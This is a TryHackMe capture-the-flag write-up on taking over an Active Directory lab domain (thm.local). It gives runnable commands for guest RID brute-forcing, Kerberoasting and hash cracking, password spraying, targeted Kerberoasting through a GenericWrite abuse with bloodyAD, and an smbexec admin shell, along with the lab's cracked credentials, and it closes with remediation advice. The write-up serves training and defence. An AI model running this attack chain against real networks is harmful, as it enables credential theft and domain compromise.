#  TryHackMe: Operation Endgame Write-up

![Room Banner](PoC/63c131e50a24c3005eb34678-1716506240703.png)

## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Operation Endgame
- **Difficulty:** Hard
- **Category / Domain:** Active Directory Exploitation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `RustScan` | `Nmap` | `enum4linux-ng` | `NetExec (nxc)` | `ldapsearch` | `Impacket` | `bloodyAD` | `BloodHound` | `John the Ripper` | `Hashcat` | `xFreeRDP`
---

## 🎯 Scenario & Objective
The primary objective of this challenge is to identify misconfigurations within an **Active Directory (`thm.local`)** environment and escalate privileges step-by-step to gain full control over the **Domain Controller (`ad.thm.local`)**.

---

## 📋 Executive Summary
An internal penetration test was conducted against the `thm.local` domain to identify privilege escalation paths. Initial access was achieved via anonymous SMB/LDAP enumeration and Kerberoasting using Guest privileges, followed by password spraying and a `GenericWrite` ACL abuse (`Targeted Kerberoasting`) to compromise a privileged user. Hardcoded credentials discovered in a local PowerShell script (`C:\Scripts\syncer.ps1`) ultimately led to full **Domain Controller** compromise.



## 🛠️ Tools Used
* **Enumeration:** `RustScan`, `Nmap`, `enum4linux-ng`, `NetExec (nxc)` / `CrackMapExec`, `ldapsearch`
* **Exploitation & Dumping:** `Impacket` (`GetNPUsers.py`, `GetUserSPNs.py`, `smbexec.py`), `bloodyAD`
* **Analysis & Cracking:** `BloodHound`, `John the Ripper` / `Hashcat`
* **Access:** `xFreeRDP`

---

## 🚀 Attack Chain & Walkthrough

### 1. Initial Enumeration
Port Scan

First, scan the target machine using `RustScan` and `Nmap` to identify open ports and running services.
```bash
rustscan -a 10.49.130.208 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt 
```
```bash
nmap -sS -sV -sC -vv -T5 10.49.130.208 -oN scan.txt -A
```
***Output***

```bash
PORT     STATE SERVICE           REASON          VERSION
53/tcp   open  domain?           syn-ack ttl 126
80/tcp   open  http              syn-ack ttl 126 Microsoft-IIS/10.0
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec?     syn-ack ttl 126
135/tcp  open  msrpc?            syn-ack ttl 126
139/tcp  open  netbios-ssn?      syn-ack ttl 126
389/tcp  open  ldap?             syn-ack ttl 126
443/tcp  open  https?            syn-ack ttl 126
445/tcp  open  microsoft-ds?     syn-ack ttl 126
464/tcp  open  kpasswd5?         syn-ack ttl 126
593/tcp  open  ncacn_http        syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ldapssl?          syn-ack ttl 126
3268/tcp open  globalcatLDAP?    syn-ack ttl 126
3269/tcp open  globalcatLDAPssl? syn-ack ttl 126
3389/tcp open  ms-wbt-server?    syn-ack ttl 126
| ssl-cert: Subject: commonName=ad.thm.local
```


* **Findings:** The domain name is `thm.local`, and the Domain Controller is `ad.thm.local`.
* Enumerate valid domain users (`users.txt`) via SMB RID brute-forcing using Guest access:
```bash
nxc smb 10.49.130.208 -u 'guest' -p '' --rid-brute
```

* Add the target IP and domain names to `/etc/hosts` (`10.49.130.208 thm.local ad.thm.local`):
```bash
nano /etc/hosts
cat /etc/hosts
```

* Enumerate accessible SMB shares and verify anonymous/Guest LDAP binding:
```bash
nxc smb ad.thm.local -u 'guest' -p '' --shares
nxc ldap ad.thm.local -u 'guest' -p ''
```

---

### 2. Initial Access (Kerberoasting & Password Spraying)
Perform **Kerberoasting** using the Guest account to request Service Principal Name (SPN) tickets and extract hashes:
```bash
nxc ldap ad.thm.local -u 'guest' -p '' --kerberoasting kerberoastables.txt
```
*(Alternative using Impacket)*:
```bash
GetUserSPNs.py thm.local/guest -no-pass -dc-ip 10.49.130.208 -request -outputfile kerberoast.hashes
```

Crack the retrieved hash using `John the Ripper` with the `rockyou.txt` wordlist to recover the user credentials:
```bash
john kerberoastables.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show kerberoastables.txt
```


* Crack the retrieved hash using `John the Ripper` or `Hashcat` to recover the credentials for `CODY_ROY`:
  * **Username:** `CODY_ROY`
  * **Password:** `MKO)mko0`

* Extract all domain usernames using `cody_roy`'s credentials and save them to `users.txt` for password spraying:

```bash
nxc ldap ad.thm.local -u 'cody_roy' -p 'MKO)mko0' --users | grep "LDAP" | awk '{print \$5}' | grep -v "Share" | grep -v "Permissions" | grep -v -- "---" > users.txt
```

* Perform **Password Spraying** across the enumerated user list to discover that `ZACHARY_HUNT` shares the same password.

```bash
nxc smb <TARGET_IP> -u users.txt -p 'MKO)mko0' --continue-on-success
```

---

### 3. Privilege Escalation (BloodHound & Targeted Kerberoasting)
Analyze the Active Directory attack paths using `BloodHound`, which reveals that `ZACHARY_HUNT` holds **GenericWrite** permissions over `JERRI_LANCASTER`.

1. Use `bloodyAD` to set a fake SPN on the `JERRI_LANCASTER` account:
```bash
bloodyAD --host <TARGET_IP> -d thm.local -u ZACHARY_HUNT -p 'MKO)mko0' set object JERRI_LANCASTER servicePrincipalName -v 'http/fake'
```

2. Execute **Targeted Kerberoasting** to dump and crack the account's hash:
```bash
GetUserSPNs.py thm.local/ZACHARY_HUNT:'MKO)mko0' -dc-ip <TARGET_IP> -request
```
* After cracking the hash, recover the password for `JERRI_LANCASTER`: `lovinlife!`

---

### 4. Lateral Movement & Domain Admin Access (RDP to Domain Admin)
Log into the target machine via RDP using `xFreeRDP` with `JERRI_LANCASTER`'s credentials:
```bash
xfreerdp /u:JERRI_LANCASTER /p:'lovinlife!' /v:<TARGET_IP>
```
* Inside the system, inspect `C:\Scripts\syncer.ps1` to uncover hardcoded credentials for the Domain Admin `SANFORD_DAUGHERTY` (`RESET_ASAP123`).
* Finally, use `smbexec.py` to obtain an administrative shell on the Domain Controller and retrieve the root flag:

```bash
smbexec.py thm.local/SANFORD_DAUGHERTY:'RESET_ASAP123'@<TARGET_IP>
```

---

## 📸 Proof of Concept (PoC Screenshots)
*(Place your screenshots inside a `PoC` directory in your repository and update the filenames below)*
* ![Nmap Scan](./PoC/nmap.png)
* ![BloodHound Path](./PoC/bloodhound.png)
* ![Root Flag](./PoC/flag.png)

---

## 🛡️ Remediation
* **Disable Guest & Anonymous Access:** Restrict anonymous LDAP binds and disable SMB Guest authentication across the domain.
* **Enforce Strong Password Policies:** Use complex, unique passwords for service accounts and prevent password reuse across multiple domain users.
* **Eliminate Hardcoded Credentials:** Remove plaintext passwords from scripts and configuration files, opting for secure credential managers or Managed Service Accounts (gMSA).

